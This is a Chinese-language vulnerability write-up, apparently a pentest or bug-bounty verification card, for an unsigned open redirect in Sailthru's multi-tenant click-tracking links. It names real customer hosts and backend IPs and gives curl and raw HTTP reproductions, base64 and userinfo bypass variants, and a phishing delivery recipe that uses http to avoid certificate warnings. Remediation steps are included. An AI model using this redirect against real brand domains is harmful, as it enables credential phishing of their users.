# 适用条件 / 判据

1. 目标子域 CNAME 指向 `cb.sailthru.com`（常见：`ha-link.sailthru.com` → `haproxy-prod-link-nlb-*.elb.us-east-1.amazonaws.com`）。
2. 访问 `http://<host>/click/x/<b64url(https://example.com)>` 返回 302 且 `Location: https://example.com`。
3. 若 raw 形态 `/click/x/https://evil.example/x` 被改写为 `Location: http://<品牌域>`（域名约束），说明 base64 形态就是绕过点。
4. 入口形态：`http://<host>/click/<任意段>/<base64url(目标URL)>[/<任意 token>]`。

# 检测（一条命令）

```bash
python3 -c 'import base64;print(base64.urlsafe_b64encode(b"https://example.com/p").decode().rstrip("="))'
# 假设得到 aHR0cHM6Ly9leGFtcGxlLmNvbS9w
curl -i --noproxy '*' "http://<host>/click/x/aHR0cHM6Ly9leGFtcGxlLmNvbS9w"
# 命中：HTTP/1.1 302 + location: https://example.com/p
```

# 实测矩阵（2026-11-18，可照抄复现）

前置：无需凭据/账号；用 `http://` 访问（证书为 `CN=cb.sailthru.com`，不含客户主机名，且根路径无 HSTS）；
目标 URL 做 URL-safe base64 去掉 `=` 填充（标准 base64 + `%3D` 亦可）。

```http
GET /click/x/aHR0cHM6Ly9leGFtcGxlLmNvbS9xYTk0MTM HTTP/1.1
Host: link2.coindesk.com
Connection: close

HTTP/1.1 302 Found
location: https://example.com/qa9413
cache-control: no-cache, no-store
content-length: 0
```

- 四台同构主机 `link2 / link.local / link.staging / link.consensus .<客户域>` 的 HTTP+HTTPS 全部 302 到同一 Location；
- **主邮件链接域 `link.<客户域>` 同样命中**，且用真实 bid/token 形态 `/click/21922452.1/<b64>/<32hex token>` 也返回验证者目标；
- **共享基建 `cb.sailthru.com`、`ha-link.sailthru.com` 本身也命中** → Sailthru 多租户通用行为，不限于单一客户；
- NLB 三个后端 IP 直连一致（DNS 不可用时的复现手段）：
  `curl -i --noproxy '*' --resolve link2:<port>:3.222.82.214 http://link2/click/x/<b64>`
  另两节点：`107.20.71.201`、`3.226.166.212`；
- **无签名校验**：`/click/x/<b64>`、`/click/0/<b64>`、`/click/9999999999999999/<b64>/deadbeef` 均返回同一 Location → 任意第三方可离线构造链接；
- **阳性对照（解码保真）**：`b64url(https://www.coindesk.com/markets)` → `location: https://www.coindesk.com/markets`；
- **绕过对照**：raw `/click/x/https://evil.example/x` → `location: http://coindesk.com`（被域名约束重写）；base64 同目标 → `location: https://evil.example/x`；
- 目标 URL 自带的 `?query` / `#fragment` 会被完整保留在 Location 中；
- 变体可写入 `//evil.example/x`（协议相对，浏览器按外域解析）、`https://www.coindesk.com@evil.example/x`（userinfo 混淆）、`javascript:`、`data:`；
- **不可升级项（已实测证否）**：
  * 追加在 `/click/...` 自身的 query 不会被转发（`?code=` 丢失）→ 不能借此偷 OAuth code；
  * base64 目标内注入裸 CRLF 会导致解析失败兜底为 `Location: http://<品牌域>`，无响应头注入；
  * link 域无 HTML 反射/落地（302 空体或 application/json 404）→ 不构成 output encoding validation，不能偷主域会话；
  * `javascript:`/`data:` 虽被回写进 Location，但浏览器普遍拦截服务端 Location 的脚本协议导航（未实测执行，勿当 output encoding validation 报）。

# 利用形态（钓鱼）

```
http://link.<客户域>/click/<任意>/<b64url(https://验证者克隆登录页)>
```
- 域名属客户官方品牌域，邮件网关/URL 信誉库通常放行；
- 客户 link 域普遍无 HSTS，证书是 `CN=cb.sailthru.com`（不含客户主机名），因此必须用 `http://` 交付才不会触发证书告警；
- 可用于二次跳转/短链（保留 query 与 fragment）。

# 常见失败原因

- 用了 `https://` → 证书主机名不匹配（除非目标客户证书覆盖）；
- 走了本地/内网代理导致响应被改写 → 必须 `--noproxy '*'`；
- base64 未做 URL-safe（`+`/`/`/`=` 未处理）→ 路径被切段，302 兜底到品牌域；
- 目标写了 raw URL 而非 base64 → 被域名约束重写为 `http://<品牌域>`，误判为"不可利用"。

# 修复要点

- 服务端对 bid+dest+token 做 HMAC/签名校验；
- 解码后仅允许 https + 受信域白名单，拒绝 `javascript:`/`data:`/`//`/userinfo；
- 品牌 link 域启用 HSTS + 覆盖主机名的证书；
- 向 Sailthru 反馈多租户共享跳转的通用开放重定向。